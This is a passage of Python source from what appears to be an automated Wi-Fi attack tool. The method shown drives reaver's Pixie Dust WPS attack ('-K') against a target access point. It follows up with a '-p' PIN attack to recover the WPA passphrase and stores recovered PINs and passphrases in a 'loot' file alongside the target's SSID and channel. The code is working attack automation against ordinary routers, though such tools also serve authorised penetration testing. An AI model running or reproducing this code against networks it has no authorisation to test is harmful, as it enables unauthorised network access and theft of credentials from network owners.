                parsed = parse_wps_output(self._read_log(log_path))
                if parsed["pin"]:
                    pin = parsed["pin"]
                if parsed["psk"]:
                    psk = parsed["psk"]
                with self._lock:
                    self._pin = pin
                    self._psk = psk

            attack_deadline_seconds = attack_seconds
            run_reaver(["-K"], attack_deadline_seconds, "attack", "running")
            if (pin and not psk and not self._stop.is_set() and
                    self._clock() < deadline - 1.0):
                remaining = max(5.0, min(45.0, deadline - self._clock()))
                run_reaver(["-p", pin], remaining, "pin", "running")

            result["pin"] = pin
            result["psk"] = psk
            if self._stop.is_set() and not (pin or psk):
                result["stopped"] = True
                raise RuntimeError("Stopped during WPS attack")
            if pin or psk:
                result["ok"] = True
                result["loot_file"] = self._save_wps_loot(
                    target, ssid, channel, pin, psk)
                result["message"] = ("WPS PSK recovered" if psk else
                                     "WPS PIN recovered")
            else:
                result["error"] = ("No WPS PIN recovered (AP likely "
                                   "patched or not vulnerable)")
                result["message"] = result["error"]
        except Exception as exc:
            result["ok"] = False
            result["error"] = str(exc)
            result["message"] = str(exc)
            result["pin"] = self._pin
            result["psk"] = self._psk
        finally:
            result["log_tail"] = self._tail_lines(8)
            result["elapsed"] = int(max(0.0, self._clock() - start))
        return result
